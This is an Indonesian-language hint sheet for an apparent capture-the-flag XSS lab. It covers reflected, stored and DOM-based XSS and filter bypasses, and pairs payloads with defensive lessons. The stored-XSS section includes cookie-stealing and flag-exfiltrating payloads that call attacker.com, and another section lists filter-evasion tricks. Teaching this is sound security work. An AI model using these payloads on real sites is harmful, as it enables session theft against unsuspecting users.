# Hints dan Pembelajaran - XSS (Cross-Site Scripting)

## Reflected XSS
**Deskripsi**: Input yang langsung ditampilkan tanpa sanitasi
**Cara Pendekatan**:
- Periksa semua input form (search box, comment box, etc)
- Coba input `<script>alert(1)</script>` atau payload sederhana lainnya
- Lihat apakah input langsung tampil di halaman tanpa sanitasi
- Perhatikan URL untuk kemungkinan DOM-based XSS

**Payload Umum**:
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><script>alert('XSS')</script>
```

**Pembelajaran Keamanan**:
- Gunakan HTML encoding untuk output (htmlspecialchars di PHP)
- Implementasi Content Security Policy (CSP)
- Validasi input di server-side

---

## Stored XSS
**Deskripsi**: Input yang disimpan ke database dan ditampilkan ke pengguna lain
**Cara Pendekatan**:
- Cari fitur yang menyimpan data pengguna (komentar, profil, pesan)
- Simpan payload XSS ke dalam database
- Tunggu atau refresh halaman untuk melihat payload tereksekusi
- Perhatikan bagian mana yang menampilkan data pengguna

**Payload Umum**:
```html
<script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>
<iframe src="javascript:alert('XSS')">
<svg><script>alert('XSS')</script></svg>
```

**Untuk Mendapatkan Flag**:
- Di challenge ini, flag disembunyikan dalam elemen dengan id 'admin-flag'
- Script kamu hanya akan bisa membaca flag jika dijalankan oleh admin bot
- Coba payload seperti: `<script>fetch('http://attacker.com/steal?flag='+document.getElementById('admin-flag').innerText)</script>`

**Pembelajaran Keamanan**:
- Sanitasi input sebelum menyimpan ke database
- Gunakan HTML purifier library
- Jangan pernah trust input dari pengguna

---

## DOM-Based XSS
**Deskripsi**: XSS yang terjadi di sisi client melalui manipulasi DOM
**Cara Pendekatan**:
- Periksa JavaScript code untuk penggunaan variabel dari URL (location.hash, URL parameters)
- Lihat fungsi-fungsi seperti innerHTML, document.write, eval
- Manipulasi bagian URL setelah # atau parameter URL

**Payload Umum**:
```html
#<img src=x onerror=alert('XSS')>
javascript:alert('XSS')
"><img src=x onerror=alert('XSS')>
```

**Pembelajaran Keamanan**:
- Jangan gunakan data dari URL langsung ke DOM
- Gunakan textContent alih-alih innerHTML
- Gunakan DOMPurify untuk sanitasi

---

## XSS Filter Bypass
**Deskripsi**: Menghindari filter yang ada untuk tetap bisa melakukan XSS
**Coba berbagai teknik bypass**:
- Case alternation: `<ScRiPt>alert(1)</ScRiPt>`
- Tag splitting: `<scr<script>ipt>alert(1)</script>`
- Character encoding: `%3Cscript%3Ealert(1)%3C%2Fscript%3E`
- Null bytes: `<script>alert(1)%00</script>`

**Pembelajaran Keamanan**:
- Blacklist filtering tidak efektif
- Gunakan whitelist atau sanitization library
- Implementasi multiple layer protection